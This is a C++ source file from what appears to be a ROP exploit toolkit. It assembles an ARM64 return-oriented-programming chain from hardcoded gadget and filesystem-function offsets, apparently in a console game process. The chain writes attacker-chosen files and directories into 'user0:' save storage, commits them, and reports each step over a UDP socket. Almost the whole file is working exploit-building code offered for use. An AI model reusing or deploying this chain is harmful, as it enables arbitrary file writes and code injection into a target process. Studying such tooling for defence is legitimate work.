#include "rop_image.hpp"

#include <algorithm>
#include <cstring>
#include <limits>

namespace quickrop::rop {
namespace {

constexpr uint64_t PACKET = ScratchLayout::kPacket;
constexpr uint64_t HANDLE = ScratchLayout::kHandle;
constexpr uint64_t WRITE_OPTION = ScratchLayout::kWriteOption;
constexpr uint64_t PATH = ScratchLayout::kPath;
constexpr uint64_t COMMIT_PATH = ScratchLayout::kCommitPath;

struct FilesystemRvas {
    uint64_t create_directory = 0x617a0a0;
    uint64_t delete_file = 0x617b030;
    uint64_t create_file = 0x617b040;
    uint64_t open_file = 0x617a450;
    uint64_t write_file = 0x617b6c0;
    uint64_t flush_file = 0x617b050;
    uint64_t close_file = 0x617a480;
    uint64_t commit = 0x617a090;
};

constexpr FilesystemRvas kFs{};

bool valid_path(const std::string& path) {
    if (!path.starts_with("user0:/") ||
        path.size() >= ScratchLayout::kPathBytes || path.size() <= 7) return false;
    const std::string relative = path.substr(7);
    if (relative.back() == '/' ||
        std::any_of(relative.begin(), relative.end(), [](unsigned char ch) {
            return ch < 0x20 || ch == 0x7f;
        })) return false;
    for (size_t i = 0; i + 1 < relative.size(); ++i) {
        if (static_cast<unsigned char>(relative[i]) == 0xc2 &&
            static_cast<unsigned char>(relative[i + 1]) >= 0x80 &&
            static_cast<unsigned char>(relative[i + 1]) <= 0x9f) return false;
    }
    size_t start = 0;
    while (start < relative.size()) {
        const size_t end = relative.find('/', start);
        const auto segment = relative.substr(start, end - start);
        if (segment.empty() || segment == "." || segment == ".." ||
            segment.find(':') != std::string::npos || segment.find('\\') != std::string::npos) {
            return false;
        }
        if (end == std::string::npos) break;
        start = end + 1;
    }
    return true;
}

void put_word(std::array<uint8_t, 32>& bytes, size_t offset, uint64_t value, size_t length) {
    for (size_t i = 0; i < length; ++i) bytes[offset + i] = static_cast<uint8_t>(value >> (i * 8));
}

bool make_scratch(const std::string& path, std::array<uint8_t, SCRATCH_SIZE>& scratch) {
    if (!valid_path(path)) return false;
    scratch.fill('R');
    std::fill(scratch.begin(), scratch.begin() + 64, 0);
    std::fill(scratch.begin() + PATH, scratch.begin() + PATH + ScratchLayout::kPathBytes, 0);
    std::copy(path.begin(), path.end(), scratch.begin() + PATH);
    std::fill(scratch.begin() + COMMIT_PATH,
              scratch.begin() + COMMIT_PATH + ScratchLayout::kPathBytes, 0);
    constexpr char commit[] = "user0";
    std::copy(std::begin(commit), std::end(commit), scratch.begin() + COMMIT_PATH);
    return true;
}

bool validate(const Inputs& inputs, std::string& error) {
    if (inputs.files.empty() || inputs.files.size() > 16 || inputs.directories.size() > 8) {
        error = "multifile requires 1..16 files and 0..8 directories";
        return false;
    }
    constexpr uint64_t kMaxAddress = 1ULL << 48;
    if (inputs.main_base < 0x1000 || inputs.main_base >= kMaxAddress ||
        inputs.main_base % 4096 != 0 || inputs.frame_pointer < 0x1000 ||
        inputs.frame_pointer >= kMaxAddress || inputs.frame_pointer % 16 != 0 ||
        inputs.payload_size == 0 || inputs.payload_size > MAX_PAYLOAD_BYTES ||
        inputs.payload_pointer < 0x1000 || inputs.payload_pointer >= kMaxAddress ||
        inputs.payload_size > kMaxAddress - inputs.payload_pointer ||
        inputs.scratch_pointer < 0x1000 || inputs.scratch_pointer >= kMaxAddress ||
        SCRATCH_SIZE > kMaxAddress - inputs.scratch_pointer || inputs.scratch_pointer % 8 != 0 ||
        inputs.report.port == 0) {
        error = "unsafe multifile pointer or socket geometry";
        return false;
    }
    for (const auto& file : inputs.files) {
        if (!valid_path(file.path) || file.offset > inputs.payload_size ||
            file.size > inputs.payload_size - file.offset) {
            error = "invalid multifile entry: " + file.path;
            return false;
        }
    }
    for (const auto& directory : inputs.directories) {
        if (!valid_path(directory)) {
            error = "invalid directory path: " + directory;
            return false;
        }
    }
    return true;
}

class Builder {
public:
    explicit Builder(const Inputs& inputs)
        : stack(inputs.main_base, kMaxChainBytes), run_id(inputs.run_id), fd(inputs.scratch_pointer),
          packet(inputs.scratch_pointer + PACKET) {}

    bool setup_udp(SocketAddress report) {
        if (!connect(stack, report, fd)) return false;
        for (size_t i = 0; i < 2; ++i) {
            uint64_t word = 0;
            for (size_t byte = 0; byte < 8; ++byte) {
                word |= static_cast<uint64_t>(run_id[i * 8 + byte]) << (8 * byte);
            }
            if (!header_word(stack, packet, i + 1, word, api(rva::MOV_W0_2))) return false;
        }
        return true;
    }

    bool set_path(uint64_t scratch_path, const std::string& text) {
        if (text.size() >= ScratchLayout::kPathBytes) return false;
        std::vector<uint8_t> bytes(text.begin(), text.end());
        bytes.push_back(0);
        while (bytes.size() % 8 != 0) bytes.push_back(0);
        for (size_t i = 0; i < bytes.size(); i += 8) {
            uint64_t word = 0;
            for (size_t byte = 0; byte < 8; ++byte) {
                word |= static_cast<uint64_t>(bytes[i + byte]) << (8 * byte);
            }
            const uint64_t address = scratch_path + i;
            if (!mov_w0_2_x19(stack, word, rva::X8_LOAD) ||
                !stack.x8(0, api(rva::WRITER), 0, 0, address - 0x30) ||
                !stack.writer(api(rva::MOV_W0_2), 0, 0, 0, 0)) return false;
        }
        return true;
    }

    bool create_directory(uint64_t path, uint16_t ordinal) {
        return path_call(kFs.create_directory, path) &&
               result({Phase::Prepare, Call::CreateDirectory, ordinal}, api(rva::MOV_W0_2),
                      false, {0, 0});
    }

    bool write_file(size_t file_index, const PayloadFile& file, const Inputs& inputs) {
        const uint64_t path = inputs.scratch_pointer + PATH;
        const uint64_t handle = inputs.scratch_pointer + HANDLE;
        const uint64_t write_option = inputs.scratch_pointer + WRITE_OPTION;
        const uint64_t fp = inputs.frame_pointer;
        const uint64_t caller_fp = fp - 61 * 16 + 126 * 16;
        const uint16_t ordinal = static_cast<uint16_t>(file_index);
        if (!set_path(path, file.path) || !delete_file(path, ordinal) ||
            !create_file(path, file.size, ordinal)) return false;
        if (file.size == 0) {
            return open_file(path, handle, ordinal, rva::MOV_X2_X0, {handle - 0x28, 0}) &&
                   flush_close(handle, fp, caller_fp);
        }
        const uint64_t file_data = inputs.payload_pointer + file.offset;
        if (!open_file(path, handle, ordinal, rva::X8_LOAD, {file_data, 0})) return false;
        const size_t chunks = (file.size - 1) / CHUNK_MAX + 1;
        size_t chunk_index = 0;
        for (size_t offset = 0; offset < file.size; offset += CHUNK_MAX) {
            const size_t count = std::min(file.size - offset, CHUNK_MAX);
            if (!write_chunk(ordinal, offset, count, file_data + offset, handle,
                             write_option, caller_fp, ++chunk_index == chunks)) return false;
        }
        return flush_close(handle, fp, caller_fp);
    }

    bool commit(uint64_t address, uint64_t fp) {
        const uint64_t caller_fp = fp - 61 * 16 + 126 * 16;
        return path_call(kFs.commit, address) &&
               result({Phase::SaveCommit, Call::Commit, 0}, api(rva::MOV_X1_X0), false,
                      {fp - 0x30, caller_fp}) &&
               stack.mov_x1_x0(api(rva::WRITER), 0, fp - 0x30) &&
               stack.writer(api(rva::MOV_X1_X0), api(rva::ORIGINAL_LR), fp - 0x30, 0, 0) &&
               stack.mov_x1_x0(api(rva::WRITER), api(rva::ORIGINAL_LR), fp - 0x28) &&
               stack.writer(api(rva::MOV_X1_X20), 7, 0, 0, 0) &&
               stack.mov_x1_x20(api(rva::RETURN_FRAME), {}) &&
               stack.return_frame(fp);
    }

    Stack stack;
    std::vector<CallStep> plan;

private:
    uint64_t api(uint64_t address) const { return stack.api(address); }

    bool result(CallStep step, uint64_t next, bool call_return,
                std::pair<uint64_t, uint64_t> restore) {
        if (plan.size() >= std::numeric_limits<uint32_t>::max()) return false;
        const auto header = report_header(run_id, step, static_cast<uint32_t>(plan.size() + 1));
        plan.push_back(step);
        const uint64_t result_address = packet + 32;
        if (call_return) {
            if (!stack.call_x3x4(api(rva::WRITER), result_address - 0x30, 0)) return false;
        } else if (!stack.pure_blr(api(rva::WRITER), 0, result_address - 0x30)) {
            return false;
        }
        if (!stack.writer(api(rva::MOV_W0_2), 0, 0, 0, 0)) return false;
        for (size_t index : {size_t(0), size_t(3)}) {
            uint64_t word = 0;
            for (size_t byte = 0; byte < 8; ++byte) {
                word |= static_cast<uint64_t>(header[index * 8 + byte]) << (byte * 8);
            }
            if (!header_word(stack, packet, index, word, api(rva::MOV_W0_2))) return false;
        }
        return send_scratch(stack, fd, packet, 40, api(rva::ZERO_X0), restore.first,
                            restore.second) && stack.zero_x0(next);
    }

    bool path_call(uint64_t thunk, uint64_t path) {
        return mov_w0_2_x19(stack, path, rva::X8_LOAD) &&
               stack.x8(api(thunk), api(rva::PURE_BLR), 0, 0, 0);
    }

    bool delete_file(uint64_t path, uint16_t ordinal) {
        return path_call(kFs.delete_file, path) &&
               result({Phase::FullZip, Call::DeleteFile, ordinal}, api(rva::MOV_W0_2), false,
                      {0, 0});
    }

    bool create_file(uint64_t path, size_t size, uint16_t ordinal) {
        return mov_w0_2_x19(stack, path, rva::X8_LOAD) &&
               stack.x8(api(kFs.create_file), api(rva::MOV_X1_X20), size, 0, 0) &&
               stack.mov_x1_x20(api(rva::PURE_BLR), {}) &&
               result({Phase::FullZip, Call::CreateFile, ordinal}, api(rva::MOV_W0_2), false,
                      {0, 0});
    }

    bool open_file(uint64_t path, uint64_t handle, uint16_t ordinal, uint64_t next,
                   std::pair<uint64_t, uint64_t> carried) {
        return mov_w0_2_x19(stack, 3, rva::X8_LOAD) &&
               stack.x8(0, api(rva::MOV_X2_X0), 0, 0, 0) &&
               stack.mov_x2_x0(api(rva::MOV_W0_2)) &&
               mov_w0_2_x19(stack, handle, rva::X8_LOAD) &&
               stack.x8(api(kFs.open_file), api(rva::MOV_X1_X20), path, 0, 0) &&
               stack.mov_x1_x20(api(rva::PURE_BLR), {}) &&
               result({Phase::FullZip, Call::OpenFile, ordinal}, api(next), false, carried);
    }

    bool write_chunk(uint16_t ordinal, size_t offset, size_t count, uint64_t data,
                     uint64_t handle, uint64_t write_option, uint64_t caller_fp, bool last) {
        return stack.x8(api(kFs.write_file), api(rva::MOV_X2_X0), offset, 0, handle - 0x28) &&
               stack.mov_x2_x0(api(rva::MOV_X1_X20)) &&
               stack.mov_x1_x20(api(rva::ZERO_X0),
                                {0, 0, write_option, count, 0, handle - 0x28, 0}) &&
               stack.zero_x0(api(rva::LOAD_HANDLE)) &&
               stack.load_handle(api(rva::CALL_X3X4), handle - 0x28) &&
               result({Phase::FullZip, Call::WriteFile, ordinal},
                      api(last ? rva::MOV_X2_X0 : rva::X8_LOAD), true,
                      {last ? handle - 0x28 : data + count, caller_fp});
    }

    bool flush_close(uint64_t handle, uint64_t fp, uint64_t caller_fp) {
        return stack.mov_x2_x0(api(rva::X8_LOAD)) &&
               stack.x8(api(kFs.flush_file), api(rva::LOAD_HANDLE), 0, 0, handle - 0x28) &&
               stack.load_handle(api(rva::PURE_BLR), handle - 0x28) &&
               result({Phase::FullZip, Call::FlushFile, 0}, api(rva::MOV_X2_X0), false,
                      {fp - 0x30, caller_fp}) &&
               stack.mov_x2_x0(api(rva::X8_LOAD)) &&
               stack.x8(api(kFs.close_file), api(rva::LOAD_HANDLE), 0, 0, handle - 0x28) &&
               stack.load_handle(api(rva::PURE_BLR), handle - 0x28) &&
               result({Phase::FullZip, Call::CloseFile, 0}, api(rva::MOV_W0_2), false,
                      {fp - 0x30, caller_fp});
    }

    std::array<uint8_t, 16> run_id;
    uint64_t fd;
    uint64_t packet;
};

}

std::array<uint8_t, 32> report_header(const std::array<uint8_t, 16>& run_id,
                                      CallStep step, uint32_t sequence) {
    std::array<uint8_t, 32> header{};
    std::memcpy(header.data(), "BRP2", 4);
    header[4] = 2;
    header[5] = step.call == Call::CloseFile ? 1 : 0;
    put_word(header, 6, static_cast<uint16_t>(step.phase), 2);
    std::copy(run_id.begin(), run_id.end(), header.begin() + 8);
    put_word(header, 24, static_cast<uint16_t>(step.call), 2);
    put_word(header, 26, step.ordinal, 2);
    put_word(header, 28, sequence, 4);
    return header;
}

bool scratch_template(const std::string& path,
                      std::array<uint8_t, SCRATCH_SIZE>& scratch, std::string& error) {
    error.clear();
    if (make_scratch(path, scratch)) return true;
    error = "Invalid rooted scratch template path.";
    return false;
}

bool build_image(const Inputs& inputs, Image& image, std::string& error) {
    error.clear();
    image = {};
    if (!validate(inputs, error)) return false;
    if (!scratch_template(inputs.files[0].path, image.scratch, error)) return false;
    Builder builder(inputs);
    if (!builder.setup_udp(inputs.report)) {
        error = builder.stack.error().empty() ? "invalid native socket frame" : builder.stack.error();
        return false;
    }
    const uint64_t path = inputs.scratch_pointer + PATH;
    for (size_t i = 0; i < inputs.directories.size(); ++i) {
        if (!builder.set_path(path, inputs.directories[i]) ||
            !builder.create_directory(path, static_cast<uint16_t>(i))) {
            error = builder.stack.error().empty() ? "invalid directory frame" : builder.stack.error();
            return false;
        }
    }
    for (size_t i = 0; i < inputs.files.size(); ++i) {
        if (!builder.write_file(i, inputs.files[i], inputs)) {
            error = builder.stack.error().empty() ? "invalid file frame" : builder.stack.error();
            return false;
        }
    }
    if (!builder.set_path(inputs.scratch_pointer + COMMIT_PATH, "user0") ||
        !builder.commit(inputs.scratch_pointer + COMMIT_PATH, inputs.frame_pointer)) {
        error = builder.stack.error().empty() ? "invalid commit frame" : builder.stack.error();
        return false;
    }
    size_t expected = inputs.directories.size() + 1;
    for (const auto& file : inputs.files) {
        expected += 5 + (file.size == 0 ? 0 : (file.size - 1) / CHUNK_MAX + 1);
        image.chunk_count += file.size == 0 ? 1 : (file.size - 1) / CHUNK_MAX + 1;
    }
    if (builder.plan.size() != expected) {
        error = "multifile native call plan differs from expected shape";
        return false;
    }
    if (builder.plan.size() > kMaxReportCount) {
        error = "Native save-write plan exceeds the report count bound.";
        return false;
    }
    image.source.assign(builder.stack.bytes().begin(), builder.stack.bytes().end());
    image.plan = std::move(builder.plan);
    return true;
}

bool measure_image(std::span<const std::string> directories,
                   std::span<const PayloadFile> files, size_t payload_size,
                   ImageMeasure& measure, std::string& error) {
    measure = {};
    const Inputs probe{0x6028605000ULL, 0x31500006c0ULL, 0x3180000010ULL, 0x3180559a00ULL,
                       payload_size, directories, files, SocketAddress{{127, 0, 0, 1}, 5555},
                       std::array<uint8_t, 16>{}};
    Image image;
    if (!build_image(probe, image, error)) return false;
    measure = {image.source.size(), image.plan.size()};
    return true;
}

}
